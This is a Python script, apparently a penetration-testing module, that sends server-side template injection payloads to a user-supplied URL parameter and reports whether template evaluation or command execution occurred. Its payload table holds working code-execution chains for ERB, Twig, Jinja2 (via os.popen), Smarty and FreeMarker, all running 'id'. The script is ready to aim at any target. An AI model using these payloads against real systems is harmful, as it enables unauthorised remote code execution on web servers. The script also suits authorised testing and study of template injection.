#!/usr/bin/env python3
"""
template_injection_advanced.py

Advanced Template Injection Testing Module
Tests various template engine injection techniques

Includes:
- Ruby ERB
- Twig
- Jinja2
- Detection and exploitation
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import re

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# Template injection payloads by engine
TEMPLATE_PAYLOADS = {
    'ruby_erb': [
        '<%=`id`%>',
        '<%=7*7%>',  # Should output 49
        '<%=system("id")%>',
    ],
    'twig': [
        '{{7*\'7\'}}',  # Should output 49
        '{{7*7}}',  # Should output 49
        '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}',
    ],
    'jinja2': [
        '{{7*\'7\'}}',  # Should output 7777777
        '{{7*7}}',  # Should output 49
        '{{config}}',
        '{{self.__init__.__globals__.__builtins__.__import__("os").popen("id").read()}}',
    ],
    'smarty': [
        '{7*7}',  # Should output 49
        '{php}echo "test";{/php}',
    ],
    'freemarker': [
        '${7*7}',  # Should output 49
        '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
    ],
}

def test_template_injection(endpoint_url, param_name, payload, engine, session):
    """Test template injection with a specific payload."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'engine': engine,
        'status_code': None,
        'template_detected': False,
        'code_executed': False,
        'expected_output': None,
        'actual_output': None,
        'error': None
    }
    
    # Set expected output based on payload
    if '7*7' in payload or '7*\'7\'' in payload:
        if engine == 'jinja2' and '\'7\'' in payload:
            result['expected_output'] = '7777777'
        else:
            result['expected_output'] = '49'
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
    else:
        test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
    
    try:
        resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
        result['status_code'] = resp.status_code
        result['actual_output'] = resp.text[:200]
        
        # Check for template execution
        # 1. Expected mathematical output
        if result['expected_output']:
            if result['expected_output'] in resp.text:
                result['template_detected'] = True
                result['code_executed'] = True
        
        # 2. Command execution indicators
        command_indicators = ['uid=', 'gid=', 'root:', '/bin/', 'groups=']
        if any(indicator in resp.text for indicator in command_indicators):
            result['template_detected'] = True
            result['code_executed'] = True
        
        # 3. Template error messages
        error_indicators = [
            'template', 'jinja', 'twig', 'smarty', 'freemarker',
            'syntax error', 'parse error', 'template error'
        ]
        if any(indicator in resp.text.lower() for indicator in error_indicators):
            result['template_detected'] = True  # Template engine detected, even if error
        
        # 4. Ruby ERB specific
        if engine == 'ruby_erb' and ('<%=`' in payload or '<%=system' in payload):
            if any(indicator in resp.text for indicator in command_indicators):
                result['code_executed'] = True
                result['template_detected'] = True
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 template_injection_advanced.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 template_injection_advanced.py http://target.com /render template")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/render'
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'template'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"template_injection_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("Advanced Template Injection Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing template engine injection")
    print("    Includes: Ruby ERB, Twig, Jinja2, Smarty, FreeMarker")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'TemplateInjectionTest/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test each template engine
    for engine, payloads in TEMPLATE_PAYLOADS.items():
        print(f"[*] Testing {engine}...")
        for payload in payloads[:2]:  # Limit to 2 per engine
            result = test_template_injection(full_endpoint, param_name, payload, engine, session)
            all_results.append(result)
            
            if result.get('code_executed'):
                print(f"  [CRITICAL] {engine}: Code execution confirmed!")
            elif result.get('template_detected'):
                print(f"  [✓] {engine}: Template engine detected")
    
    # Save results
    summary_path = os.path.join(results_dir, 'template_injection_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'template_engines_detected': len([r for r in all_results if r.get('template_detected')]),
            'code_executions': len([r for r in all_results if r.get('code_executed')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  Template engines detected: {len([r for r in all_results if r.get('template_detected')])}")
    print(f"  Code executions: {len([r for r in all_results if r.get('code_executed')])}")

if __name__ == "__main__":
    main()



